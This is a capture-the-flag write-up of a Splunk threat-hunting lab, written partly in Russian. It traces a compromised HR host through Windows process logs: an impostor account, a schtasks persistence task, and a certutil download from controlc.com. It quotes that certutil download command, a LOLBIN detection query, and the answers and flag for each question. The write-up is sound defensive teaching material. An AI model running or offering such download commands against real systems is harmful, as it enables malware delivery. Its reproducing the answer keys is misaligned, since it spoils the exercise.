
# Введение

One of the client’s IDS indicated a potentially suspicious process execution indicating one of the hosts from the HR department was compromised. Some tools related to network information gathering / scheduled tasks were executed which confirmed the suspicion. Due to limited resources, we could only pull the process execution logs with Event ID: 4688 and ingested them into Splunk with the index **win_eventlogs** for further investigation.

---

#### 1. How many logs are ingested from the month of March, 2022?

![](IMG/readme-1.png)

**Ответ:** `13,959`

---
#### 2. Imposter Alert: There seems to be an imposter account observed in the logs, what is the name of that user?

![](IMG/readme-2.png)

По имеющейся информации о пользователях я составил SPL-запрос который  выводит только имена пользователей и убирает дубликаты.

![](IMG/readme-3.png)

Как видно из скрина, в логах видны два пользователя с ником **Amelia**, но один имеет единицу вместо буквы `i`.
**Ответ:** `Amel1a`

---
#### 3. Which user from the HR department was observed to be running scheduled tasks?

Для проверки кто именно из HR отдела запустил Планировщик задач я опять сверился со списком пользователей и ввел запрос `index="win_eventlogs" *schtasks*` чтобы вывелись логи только с процессом планировщика задач, спустится в Fields и нажать на UserName чтобы проверить всех пользователей, сверившись им оказался **Chris.fort** 

![](IMG/readme-4.png)

![](IMG/readme-5.png)

В CommandLine записана команда, которая создаёт новую задачу с именем **OfficUpdater** (правильно будет OfficeUpdater, **намеренно сделана опечатка**)
и указывает путь к запускаемому файлу `C:\Users\Chris.fort\AppData\Local\Temp\update.exe` (легитимный путь должен быть `C:\Program Files\Common Files\Microsoft Shared\ClickToRun`). Запуск исполняемого файла из папки `AppData\Local\Temp` при загрузки системы это типичный признак закрепления

**Ответ:** `Chris.fort` 

---

#### 4. Which user from the HR department executed a system process (LOLBIN) to download a payload from a file-sharing host.

Согласно вопросу, инцидент затронул отдел HR, к которому относятся три пользователя: Haroon, Chris и Diana. Поскольку для загрузки payload злоумышленники часто используют легитимные системные утилиты Windows, способные обращаться к внешним URL, я отфильтровал события по часто используемым исполняемым файлам:

```
index="win_eventlogs" ProcessName IN ("*powershell.exe", "*pwsh.exe", "*certutil.exe", "*bitsadmin.exe", "*curl.exe", "*mshta.exe", "*regsvr32.exe")
| table UserName ProcessName CommandLine
```
  
Вывод состоял на 99% из **ProcessName**: `C:\Program Files\splunk\bin\splunk-powershell.exe` и `C:\Windows\System32\windowspowershell\v1.0\powershell.exe` с **CommandLine** `provision.ps1` и `getuserlist.ps1`

![](IMG/readme-6.png)

Я решил исключить все повторяющиеся логи добавив строку, которая оставляет только уникальные команды

```
| dedup UserName, ProcessName, CommandLine
```

![](IMG/readme-8.png)

Пользователь, запустивший системный исполняемый файл с вредоносной CommandLine, это **haroon** 

**Ответ:** `haroon`

---
#### 5. Which executable was used to download the payload? Give the filename including its extension.

Как показано на скриншоте из 4-о вопроса, это **certutil.exe** с **CommandLine** `certutil.exe -urlcache -f - https://controlc.com/e4d11035 benign.exe` 

**Ответ:** `certutil.exe`

---
#### 6. What was the date that this binary was executed by the infected host? format (YYYY-MM-DD)

![](IMG/readme-9.png)

**Ответ:** `2022-03-04`

---
#### 7. Which third-party site did the infected host contact to download the malicious payload? Give the hostname only.

Исходя из **CommandLine** который был обнаружен еще в 4 вопросе это `controlc.com`.

**Ответ:** `controlc.com`

---

#### 8. What is the name of the file that was saved on the host machine from the C2 server during the post-exploitation phase?

Здесь то же самое, в CommandLine написан ответ.

**Ответ:** `benign.exe`

---

#### 9. The suspicious file downloaded from the C2 server contained malicious content with the pattern THM{..........}; what is that pattern?

Чтобы ответить на этот вопрос нужно перейти по ссылке

![](IMG/readme-10.png)

**Ответ:** `THM{KJ&*H^B0}`

---

#### 10. What full URL did the infected host connect to? Include the scheme and path.

**Ответ:** `https://controlc.com/e4d11035`